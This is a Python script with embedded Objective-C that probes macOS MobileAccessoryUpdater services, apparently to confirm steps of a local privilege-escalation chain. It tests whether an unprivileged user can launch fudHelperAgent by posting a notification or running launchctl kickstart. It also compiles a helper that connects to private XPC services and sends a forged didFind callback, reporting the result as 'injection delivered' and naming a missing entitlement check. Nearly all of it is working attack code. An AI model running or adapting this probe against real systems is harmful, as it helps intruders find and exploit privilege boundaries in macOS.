#!/usr/bin/env python3
"""
fud_chain_probe.py — fudHelperAgent Chain Validation
=====================================================
Version 1.0.0 — zero external dependencies

THREE CHECKS:
  1. NOTIFICATION LAUNCH — can uid=501 post
     com.apple.MobileAccessoryUpdater.defaultClient.restartPending
     and cause launchd to start fudHelperAgent?

  2. XPC SERVICE NAMES — recover actual mach service names from
     the four unprobed XPC bundles, then probe them for open
     connections and protocol delivery

  3. XPC ACTIVITY CONFIG — parse fudHelperAgent plist fully
     (binary plist via plutil), extract the launchd activity
     definition to understand what periodic work it does

Usage
-----
  python3 fud_chain_probe.py [--verbose]
"""

from __future__ import annotations

import argparse
import json
import os
import subprocess
import sys
import time
from datetime import datetime
from pathlib import Path

SCRIPT_VERSION = "1.0.0"
OUTPUT_DIR = Path.cwd() / "logs"

FUD_AGENT_LABEL = "com.apple.MobileAccessoryUpdater.fudHelperAgent"
FUD_RESTART_NOTIFICATION = (
    "com.apple.MobileAccessoryUpdater.defaultClient.restartPending"
)
FUD_BINARY = (
    "/System/Library/PrivateFrameworks/"
    "MobileAccessoryUpdater.framework/Support/fudHelperAgent"
)
FUD_PLIST = (
    "/System/Library/LaunchAgents/"
    "com.apple.MobileAccessoryUpdater.fudHelperAgent.plist"
)

XPC_BUNDLE_PATHS = [
    "/System/Library/PrivateFrameworks/MobileAccessoryUpdater.framework"
    "/XPCServices/UARPUpdaterServiceUSBPD.xpc",
    "/System/Library/PrivateFrameworks/MobileAccessoryUpdater.framework"
    "/XPCServices/UARPUpdaterServiceDisplay.xpc",
    "/System/Library/PrivateFrameworks/MobileAccessoryUpdater.framework"
    "/XPCServices/UARPUpdaterServiceLegacyAudio.xpc",
    "/System/Library/PrivateFrameworks/MobileAccessoryUpdater.framework"
    "/XPCServices/EAUpdaterService.xpc",
]

# ---------------------------------------------------------------------------
# ObjC XPC probe helper
# ---------------------------------------------------------------------------

OBJC_SOURCE = r"""
#import <Foundation/Foundation.h>
#import <dlfcn.h>

static void emit(const char *svc, const char *test, const char *result,
                 double ms, const char *detail) {
    printf("RESULT|%s|%s|%s|%.0f|%s\n",
           svc, test, result, ms, detail);
    fflush(stdout);
}

@protocol AUDaemonProbe <NSObject>
@optional
- (void)progress:(double)p;
- (void)accessoryDisconnected:(id)a;
- (void)personalizationRequest:(id)r;
- (void)didFind:(BOOL)ok info:(id)i updateAvailable:(BOOL)av
   needsDownload:(BOOL)nd error:(id)e;
@end

@protocol AUServiceProbe <NSObject>
@optional
- (void)queryDeviceList:(void(^)(id))reply;
- (void)deviceClassAttached:(id)cls options:(id)opts
   withReply:(void(^)(id))reply;
- (void)findFirmwareWithOptions:(id)opts remote:(BOOL)r;
@end

@protocol UARPUpdaterProbe <NSObject>
@optional
- (void)queryDeviceList:(void(^)(id))reply;
- (void)beginSession:(id)opts reply:(void(^)(id))reply;
- (void)startSession:(void(^)(id))reply;
- (void)ping:(void(^)(BOOL))reply;
- (void)getStatus:(void(^)(id))reply;
- (void)checkForUpdates:(void(^)(id))reply;
- (void)checkForUpdatesWithOptions:(id)opts reply:(void(^)(id))reply;
- (void)currentFirmwareVersion:(void(^)(id))reply;
- (void)availableFirmwareVersion:(void(^)(id))reply;
@end

static void probe_service(const char *svc_name) {
    NSString *svc = [NSString stringWithUTF8String:svc_name];
    NSXPCConnection *conn =
        [[NSXPCConnection alloc] initWithMachServiceName:svc options:0];
    if (!conn) {
        emit(svc_name, "connect", "NO_SERVICE", 0, "");
        return;
    }

    __block BOOL invalidated = NO, interrupted = NO;
    __block double elapsed = 0;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    NSDate *t0 = [NSDate date];

    conn.invalidationHandler = ^{
        elapsed = -[t0 timeIntervalSinceNow] * 1000.0;
        invalidated = YES;
        dispatch_semaphore_signal(sem);
    };
    conn.interruptionHandler = ^{
        elapsed = -[t0 timeIntervalSinceNow] * 1000.0;
        interrupted = YES;
        dispatch_semaphore_signal(sem);
    };
    [conn resume];

    dispatch_time_t dl = dispatch_time(DISPATCH_TIME_NOW,
        (int64_t)(600 * NSEC_PER_MSEC));
    long timedout = dispatch_semaphore_wait(sem, dl);

    if (!timedout && (invalidated || interrupted)) {
        emit(svc_name, "connect", "DROPPED", elapsed,
             invalidated ? "invalidated" : "interrupted");
        [conn invalidate];
        return;
    }
    emit(svc_name, "connect", "OPEN",
         -[t0 timeIntervalSinceNow]*1000.0, "");

    /* Try queryDeviceList with reply */
    {
        conn.remoteObjectInterface =
            [NSXPCInterface interfaceWithProtocol:
             @protocol(AUServiceProbe)];
        __block id reply_val = nil;
        __block NSError *xerr = nil;
        dispatch_semaphore_t s2 = dispatch_semaphore_create(0);
        NSDate *t1 = [NSDate date];
        @try {
            id p = [conn remoteObjectProxyWithErrorHandler:^(NSError *e){
                xerr = e; dispatch_semaphore_signal(s2);
            }];
            [(id<AUServiceProbe>)p queryDeviceList:^(id r){
                reply_val = r; dispatch_semaphore_signal(s2);
            }];
        } @catch(NSException *ex) {
            emit(svc_name, "queryDeviceList", "EXCEPTION",
                 -[t1 timeIntervalSinceNow]*1000.0,
                 [[ex reason] UTF8String]?:"?");
            goto try_ping;
        }
        dispatch_time_t d2 = dispatch_time(DISPATCH_TIME_NOW,
            (int64_t)(2000 * NSEC_PER_MSEC));
        long to2 = dispatch_semaphore_wait(s2, d2);
        double el2 = -[t1 timeIntervalSinceNow]*1000.0;
        if (!to2) {
            if (xerr) {
                emit(svc_name, "queryDeviceList", "XPC_ERROR", el2,
                     [[xerr localizedDescription] UTF8String]?:"?");
            } else {
                NSString *rv = reply_val ?
                    [NSString stringWithFormat:@"REPLY:%@", reply_val]
                    : @"nil_reply";
                emit(svc_name, "queryDeviceList", "REPLY_RECEIVED",
                     el2, [rv UTF8String]);
            }
        } else {
            emit(svc_name, "queryDeviceList", "TIMEOUT_ALIVE", el2, "");
        }
    }

try_ping:;
    /* Try ping */
    {
        conn.remoteObjectInterface =
            [NSXPCInterface interfaceWithProtocol:
             @protocol(UARPUpdaterProbe)];
        __block BOOL ping_ok = NO;
        __block NSError *xerr2 = nil;
        dispatch_semaphore_t s3 = dispatch_semaphore_create(0);
        NSDate *t2 = [NSDate date];
        @try {
            id p = [conn remoteObjectProxyWithErrorHandler:^(NSError *e){
                xerr2 = e; dispatch_semaphore_signal(s3);
            }];
            [(id<UARPUpdaterProbe>)p ping:^(BOOL ok){
                ping_ok = ok; dispatch_semaphore_signal(s3);
            }];
        } @catch(NSException *ex) {
            emit(svc_name, "ping", "EXCEPTION",
                 -[t2 timeIntervalSinceNow]*1000.0,
                 [[ex reason] UTF8String]?:"?");
            goto done;
        }
        dispatch_time_t d3 = dispatch_time(DISPATCH_TIME_NOW,
            (int64_t)(2000 * NSEC_PER_MSEC));
        long to3 = dispatch_semaphore_wait(s3, d3);
        double el3 = -[t2 timeIntervalSinceNow]*1000.0;
        if (!to3) {
            if (xerr2) {
                emit(svc_name, "ping", "XPC_ERROR", el3,
                     [[xerr2 localizedDescription] UTF8String]?:"?");
            } else {
                emit(svc_name, "ping", "REPLY_RECEIVED", el3,
                     ping_ok ? "ping=YES" : "ping=NO");
            }
        } else {
            emit(svc_name, "ping", "TIMEOUT_ALIVE", el3, "");
        }
    }

    /* Try AUDaemonProtocol didFind injection */
    {
        void *h = dlopen(
            "/System/Library/PrivateFrameworks/"
            "MobileAccessoryUpdater.framework/MobileAccessoryUpdater",
            RTLD_NOW|RTLD_GLOBAL);
        Protocol *proto =
            NSProtocolFromString(@"AUDaemonProtocol")
         ?: @protocol(AUDaemonProbe);
        conn.remoteObjectInterface =
            [NSXPCInterface interfaceWithProtocol:proto];

        __block NSError *xerr3 = nil;
        dispatch_semaphore_t s4 = dispatch_semaphore_create(0);
        NSDate *t3 = [NSDate date];
        @try {
            id p = [conn remoteObjectProxyWithErrorHandler:^(NSError *e){
                xerr3 = e; dispatch_semaphore_signal(s4);
            }];
            [(id<AUDaemonProbe>)p
                didFind:YES info:nil
                updateAvailable:YES needsDownload:YES error:nil];
        } @catch(NSException *ex) {
            emit(svc_name, "didFind_inject", "EXCEPTION",
                 -[t3 timeIntervalSinceNow]*1000.0,
                 [[ex reason] UTF8String]?:"?");
            goto done;
        }
        dispatch_time_t d4 = dispatch_time(DISPATCH_TIME_NOW,
            (int64_t)(600 * NSEC_PER_MSEC));
        long to4 = dispatch_semaphore_wait(s4, d4);
        double el4 = -[t3 timeIntervalSinceNow]*1000.0;
        if (!to4) {
            if (xerr3) {
                emit(svc_name, "didFind_inject", "XPC_ERROR", el4,
                     [[xerr3 localizedDescription] UTF8String]?:"?");
            } else {
                emit(svc_name, "didFind_inject", "DELIVERED", el4,
                     "accepted — entitlement check missing on this service");
            }
        } else {
            emit(svc_name, "didFind_inject", "TIMEOUT_ALIVE", el4, "");
        }
    }

done:
    [conn invalidate];
    [NSThread sleepForTimeInterval:0.2];
}

int main(int argc, const char *argv[]) {
    @autoreleasepool {
        for (int i = 1; i < argc; i++) {
            probe_service(argv[i]);
        }
    }
    return 0;
}
"""

# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def run(args: list[str], timeout: float = 30.0) -> tuple[int, str, str]:
    try:
        r = subprocess.run(args, capture_output=True, text=True,
                           timeout=timeout, errors="replace")
        return r.returncode, r.stdout, r.stderr
    except subprocess.TimeoutExpired:
        return -1, "", f"timeout after {timeout}s"
    except FileNotFoundError:
        return -1, "", f"not found: {args[0]}"
    except Exception as e:
        return -1, "", str(e)


def section(title: str) -> None:
    print(f"\n{'=' * 70}\n  {title}\n{'=' * 70}")


def ok(msg: str) -> None:   print(f"  [+] {msg}")
def warn(msg: str) -> None: print(f"  [!] {msg}")
def info(msg: str) -> None: print(f"      {msg}")
def flag(msg: str) -> None: print(f"  [!!!] {msg}")


def fud_state() -> tuple[bool, str]:
    """Return (is_running, state_string) from launchctl."""
    rc, stdout, _ = run(
        ["launchctl", "print", f"gui/{os.getuid()}/{FUD_AGENT_LABEL}"],
        timeout=5.0,
    )
    if rc != 0:
        return False, "not registered"
    running = "state = running" in stdout
    state = "running" if running else "not running"
    pid_line = next((l for l in stdout.splitlines() if "pid" in l.lower()), "")
    if pid_line:
        state += f"  {pid_line.strip()}"
    return running, state


def compile_helper(src: str, out_path: str) -> tuple[bool, str]:
    import tempfile
    with tempfile.NamedTemporaryFile(suffix=".m", mode="w", delete=False) as f:
        f.write(src)
        src_path = f.name
    rc, _, stderr = run(
        ["clang", "-fobjc-arc", "-framework", "Foundation",
         "-O0", "-o", out_path, src_path], timeout=30.0)
    os.unlink(src_path)
    return (rc == 0), stderr.strip()


# ---------------------------------------------------------------------------
# Check 1 — Notification launch test
# ---------------------------------------------------------------------------

def check_notification_launch(verbose: bool) -> dict:
    section("CHECK 1 — Notification Launch: Can uid=501 Start fudHelperAgent?")

    result: dict = {}

    # Baseline state
    running_before, state_before = fud_state()
    ok(f"State before: {state_before}")
    result["state_before"] = state_before
    result["running_before"] = running_before

    if running_before:
        warn("fudHelperAgent already running — "
             "kill it first for a clean test:")
        info(f"  launchctl kill SIGTERM "
             f"gui/{os.getuid()}/{FUD_AGENT_LABEL}")
        info("Then re-run this script.")
        result["skipped"] = True
        return result

    # Post the notification
    ok(f"Posting notification: {FUD_RESTART_NOTIFICATION}")
    rc, _, stderr = run(
        ["notifyutil", "-p", FUD_RESTART_NOTIFICATION], timeout=5.0)
    if rc != 0:
        warn(f"notifyutil failed: {stderr.strip()}")
        result["notify_rc"] = rc
    else:
        ok("Notification posted successfully")

    # Poll for launch (up to 3s)
    launched = False
    pid = None
    for attempt in range(6):
        time.sleep(0.5)
        running_after, state_after = fud_state()
        if running_after:
            launched = True
            # Grab PID
            rc2, stdout2, _ = run(["pgrep", "-x", "fudHelperAgent"],
                                  timeout=5.0)
            pid = stdout2.strip() if rc2 == 0 else "unknown"
            break

    result["launched"] = launched
    result["pid"] = pid

    if launched:
        flag("CONFIRMED: uid=501 Darwin notification launched fudHelperAgent")
        flag(f"PID: {pid}")
        flag("CHAIN STEP 1 PROVEN:")
        flag("  uid=501 → notifyutil -p → launchd → fudHelperAgent running")
        flag("  fudHelperAgent holds com.apple.private.MobileAccessoryUpdater"
             ".defaultClient.access")
        flag("  Now probe what fudHelperAgent does on startup (check daemon logs)")

        # Grab immediate daemon logs to see what fudHelperAgent does on start
        time.sleep(1.0)
        since = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        rc3, log_out, _ = run(
            ["log", "show",
             "--predicate",
             'process == "fudHelperAgent" OR '
             'subsystem CONTAINS "fudHelper" OR '
             '(subsystem CONTAINS "accessoryupdat" AND '
             ' category CONTAINS "legacy")',
             "--last", "30s",
             "--info", "--style", "compact"],
            timeout=15.0)
        log_lines = [l for l in log_out.splitlines() if l.strip()
                     and not l.startswith("Filtering")]
        result["startup_logs"] = log_lines
        if log_lines:
            ok(f"Daemon log activity after launch ({len(log_lines)} lines):")
            for l in log_lines[:30]:
                info(l)
        else:
            info("No daemon log activity captured (may need debug logging)")
    else:
        warn("fudHelperAgent did NOT launch from notification")
        warn("Possible reasons:")
        info("  - Notification name is wrong (check plist more carefully)")
        info("  - XPC Activity trigger, not notifyd matching")
        info("  - Requires additional system state to trigger")
        # Try the XPC activity route
        ok("Attempting XPC activity trigger instead...")
        rc4, _, _ = run(
            ["launchctl", "kickstart", "-k",
             f"gui/{os.getuid()}/{FUD_AGENT_LABEL}"],
            timeout=5.0)
        time.sleep(1.0)
        running_kick, state_kick = fud_state()
        result["kickstart_launched"] = running_kick
        if running_kick:
            flag("CONFIRMED: launchctl kickstart launched fudHelperAgent")
            flag("Chain requires launchctl — still uid=501, still no root")
        else:
            info("kickstart also failed — agent may require specific trigger")

    return result


# ---------------------------------------------------------------------------
# Check 2 — XPC bundle service name recovery + probe
# ---------------------------------------------------------------------------

def check_xpc_services(verbose: bool) -> dict:
    section("CHECK 2 — Unprobed XPC Services: Name Recovery + Probe")

    service_names: list[str] = []
    bundle_info: dict = {}

    # Recover service names from Info.plist inside each bundle
    for bundle_path in XPC_BUNDLE_PATHS:
        bundle = Path(bundle_path)
        if not bundle.exists():
            warn(f"Bundle not found: {bundle_path}")
            continue

        info_plist = bundle / "Contents" / "Info.plist"
        if not info_plist.exists():
            # macOS 26 may use flat bundles
            info_plist = bundle / "Info.plist"

        rc, stdout, _ = run(
            ["plutil", "-convert", "xml1", "-o", "-",
             str(info_plist)], timeout=5.0)

        if rc != 0:
            # Try direct cat
            rc2, stdout, _ = run(["cat", str(info_plist)], timeout=5.0)

        name = bundle.stem
        bundle_info[name] = {"path": str(bundle_path), "plist_raw": stdout}

        # Extract XPCService MachServiceName
        import re
        mach_match = re.search(
            r"MachServiceName.*?<string>(.*?)</string>", stdout, re.DOTALL)
        bundle_id_match = re.search(
            r"CFBundleIdentifier.*?<string>(.*?)</string>", stdout, re.DOTALL)

        mach_name = mach_match.group(1).strip() if mach_match else None
        bundle_id = bundle_id_match.group(1).strip() \
            if bundle_id_match else None

        ok(f"Bundle: {name}")
        if mach_name:
            info(f"  MachServiceName: {mach_name}")
            service_names.append(mach_name)
            bundle_info[name]["mach_service"] = mach_name
        if bundle_id:
            info(f"  BundleIdentifier: {bundle_id}")
            bundle_info[name]["bundle_id"] = bundle_id
            # If no explicit MachServiceName, use bundle ID
            if not mach_name:
                service_names.append(bundle_id)
                bundle_info[name]["mach_service"] = bundle_id

        if verbose and stdout:
            for line in stdout.splitlines()[:30]:
                info(f"    {line}")

    # Also check via launchctl list for _accessoryupdater services
    ok("\nChecking launchctl for _accessoryupdater XPC services...")
    rc, stdout, _ = run(
        ["launchctl", "print", "system"], timeout=10.0)
    if rc == 0:
        xpc_lines = [l for l in stdout.splitlines()
                     if "accessory" in l.lower() or "uarp" in l.lower()
                     or "EAUpdater" in l or "UARP" in l]
        for l in xpc_lines[:20]:
            info(l.strip())

    # Also try: find service names from bootstrap scan
    ok("\nBootstrap scan for UARP XPC services...")
    rc2, stdout2, _ = run(
        ["launchctl", "list"], timeout=10.0)
    xpc_svcs = [l.split()[-1] for l in stdout2.splitlines()
                if ("UARP" in l or "accessory" in l.lower()
                    or "EAUpdate" in l or "uarp" in l)
                and len(l.split()) >= 3]
    for svc in xpc_svcs:
        info(f"  {svc}")
        if svc not in service_names:
            service_names.append(svc)

    if not service_names:
        warn("Could not recover service names from bundles or launchctl")
        warn("Trying common name patterns...")
        # Guess from bundle names
        base = "com.apple.MobileAccessoryUpdater"
        guesses = [
            f"{base}.UARPUpdaterServiceUSBPD",
            f"{base}.UARPUpdaterServiceDisplay",
            f"{base}.UARPUpdaterServiceLegacyAudio",
            f"{base}.EAUpdaterService",
        ]
        service_names = guesses

    ok(f"\nProbing {len(service_names)} services...")

    # Compile and run probe helper
    import tempfile
    with tempfile.NamedTemporaryFile(suffix="_xpc_probe", delete=False) as f:
        helper_path = f.name

    compiled, err = compile_helper(OBJC_SOURCE, helper_path)
    if not compiled:
        warn(f"Compile failed: {err}")
        return {"service_names": service_names, "probe_results": []}

    rc3, stdout3, stderr3 = run(
        [helper_path] + service_names,
        timeout=len(service_names) * 10.0 + 10.0)
    try:
        os.unlink(helper_path)
    except OSError:
        pass

    if verbose and stderr3.strip():
        info(f"helper stderr: {stderr3.strip()[:200]}")

    # Parse results
    probe_results: list[dict] = []
    for line in stdout3.splitlines():
        if not line.startswith("RESULT|"):
            continue
        parts = line.split("|", 5)
        if len(parts) < 5:
            continue
        probe_results.append({
            "service": parts[1],
            "test":    parts[2],
            "result":  parts[3],
            "ms":      parts[4],
            "detail":  parts[5] if len(parts) > 5 else "",
        })

    # Display
    current_svc = None
    open_svcs: list[str] = []
    delivered_svcs: list[str] = []
    reply_svcs: list[str] = []

    for r in probe_results:
        if r["service"] != current_svc:
            current_svc = r["service"]
            print(f"\n  [{current_svc.split('.')[-1]}]")
        indicator = {
            "OPEN":           "OPEN",
            "DELIVERED":      "DELIVERED  <-- injection accepted",
            "REPLY_RECEIVED": "REPLY      <-- daemon responded",
            "TIMEOUT_ALIVE":  "TIMEOUT    <-- alive, reply pending",
            "XPC_ERROR":      "XPC_ERROR",
            "DROPPED":        "DROPPED",
            "EXCEPTION":      "EXCEPTION",
            "NO_SERVICE":     "NO_SERVICE",
        }.get(r["result"], r["result"])
        print(f"    {r['test']:30s}  {indicator}")
        if r["detail"] and verbose:
            info(f"    {r['detail'][:100]}")

        if r["result"] == "OPEN":
            open_svcs.append(r["service"])
        elif r["result"] == "DELIVERED":
            delivered_svcs.append(r["service"])
        elif r["result"] == "REPLY_RECEIVED":
            reply_svcs.append(r["service"])

    print()
    if delivered_svcs:
        flag(f"INJECTION DELIVERED to unprobed services: "
             f"{list(dict.fromkeys(delivered_svcs))}")
    if reply_svcs:
        flag(f"REPLY RECEIVED from: {list(dict.fromkeys(reply_svcs))}")
    if open_svcs and not delivered_svcs and not reply_svcs:
        ok(f"{len(set(open_svcs))} services open, no injection delivery")

    return {
        "service_names": service_names,
        "bundle_info": bundle_info,
        "probe_results": probe_results,
        "open": list(dict.fromkeys(open_svcs)),
        "delivered": list(dict.fromkeys(delivered_svcs)),
        "replied": list(dict.fromkeys(reply_svcs)),
    }


# ---------------------------------------------------------------------------
# Check 3 — fudHelperAgent plist full parse
# ---------------------------------------------------------------------------

def check_activity_config(verbose: bool) -> dict:
    section("CHECK 3 — fudHelperAgent Plist: XPC Activity Config")

    result: dict = {}

    # plutil converts binary plist to xml
    rc, stdout, stderr = run(
        ["plutil", "-convert", "xml1", "-o", "-", FUD_PLIST],
        timeout=5.0)

    if rc != 0:
        warn(f"plutil failed: {stderr.strip()[:80]}")
        # Try strings on it
        rc2, stdout2, _ = run(["strings", FUD_PLIST], timeout=5.0)
        if rc2 == 0:
            ok("Extracted strings from binary plist:")
            for l in stdout2.splitlines():
                if l.strip():
                    info(l.strip())
        return result

    ok("Plist parsed successfully")
    result["raw_xml"] = stdout

    if verbose:
        for line in stdout.splitlines():
            info(line)

    # Key fields to extract via grep
    import re

    def extract(pattern: str) -> list[str]:
        return re.findall(pattern, stdout)

    fields = {
        "Label":          extract(r"<key>Label</key>\s*<string>(.*?)</string>"),
        "Program":        extract(r"<key>Program(?:Arguments)?</key>"
                                  r"(?:\s*<array>)?\s*<string>(.*?)</string>"),
        "ProcessType":    extract(r"<key>ProcessType</key>\s*<string>(.*?)</string>"),
        "MachServices":   extract(r"<key>(com\.apple\.[^<]+)</key>"),
        "LaunchEvents":   extract(r"<key>LaunchEvents</key>"),
        "notifyd":        extract(r"<key>(com\.apple\.notifyd.*?)</key>"),
        "Notification":   extract(r"<key>Notification</key>\s*<string>(.*?)</string>"),
        "XPCActivity":    extract(r"<key>(com\.apple\.xpc\.activity)</key>"),
        "ActivityName":   extract(r"<key>(com\.apple\.fud[^<]*)</key>"),
        "Priority":       extract(r"<key>Priority</key>\s*<string>(.*?)</string>"),
        "Delay":          extract(r"<key>Delay</key>\s*<(?:integer|real)>"
                                  r"(.*?)</(?:integer|real)>"),
        "GracePeriod":    extract(r"<key>GracePeriod</key>\s*<(?:integer|real)>"
                                  r"(.*?)</(?:integer|real)>"),
        "Repeating":      extract(r"<key>Repeating</key>\s*<(true|false)/>"),
    }

    for field, values in fields.items():
        if values:
            ok(f"{field}: {values}")
            result[field] = values

    # Highlight the notification trigger
    notifs = fields.get("Notification", [])
    if notifs:
        flag(f"Launch trigger notifications: {notifs}")
        result["launch_triggers"] = notifs
        for n in notifs:
            flag(f"  TEST: notifyutil -p '{n}'")

    # Highlight XPC activity config
    act_names = fields.get("ActivityName", [])
    if act_names:
        flag(f"XPC activity names: {act_names}")
        delays = fields.get("Delay", [])
        grace = fields.get("GracePeriod", [])
        repeat = fields.get("Repeating", [])
        if delays:
            info(f"  Delay: {delays[0]}s")
        if grace:
            info(f"  GracePeriod: {grace[0]}s")
        if repeat:
            info(f"  Repeating: {repeat[0]}")

    return result


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

def main() -> int:
    p = argparse.ArgumentParser(
        description="fudHelperAgent chain validation probe",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    p.add_argument("--verbose", "-v", action="store_true")
    p.add_argument("--skip-notify", action="store_true",
                   help="Skip notification launch test")
    p.add_argument("--skip-xpc",    action="store_true",
                   help="Skip XPC service probe")
    p.add_argument("--skip-plist",  action="store_true",
                   help="Skip plist activity config parse")
    p.add_argument("--output-dir", type=Path, default=OUTPUT_DIR)
    args = p.parse_args()

    print(f"\n{'=' * 70}")
    print(f"  fudHelperAgent Chain Probe  v{SCRIPT_VERSION}")
    print(f"  uid={os.getuid()}  euid={os.geteuid()}")
    print(f"{'=' * 70}\n")

    notify_result = (check_notification_launch(args.verbose)
                     if not args.skip_notify else {})
    xpc_result    = (check_xpc_services(args.verbose)
                     if not args.skip_xpc else {})
    plist_result  = (check_activity_config(args.verbose)
                     if not args.skip_plist else {})

    section("SUMMARY")
    launched = notify_result.get("launched") or \
               notify_result.get("kickstart_launched", False)
    delivered = xpc_result.get("delivered", [])
    replied   = xpc_result.get("replied", [])
    triggers  = plist_result.get("launch_triggers", [])

    if launched:
        flag("Chain Step 1 CONFIRMED: uid=501 can launch fudHelperAgent")
    if delivered:
        flag(f"Chain Step 2 CANDIDATE: injection delivered to {delivered}")
    if replied:
        flag(f"REPLY_RECEIVED from: {replied} — probe further")
    if triggers:
        flag(f"Confirmed launch triggers: {triggers}")

    args.output_dir.mkdir(parents=True, exist_ok=True)
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    report = {
        "timestamp": datetime.now().isoformat(),
        "notification_launch": notify_result,
        "xpc_services":        xpc_result,
        "plist_activity":      plist_result,
    }
    json_path = args.output_dir / f"fud_chain_probe_{ts}.json"
    json_path.write_text(
        json.dumps(report, indent=2, default=str), encoding="utf-8")

    print(f"\n  JSON: {json_path}\n")
    return 0


if __name__ == "__main__":
    sys.exit(main())
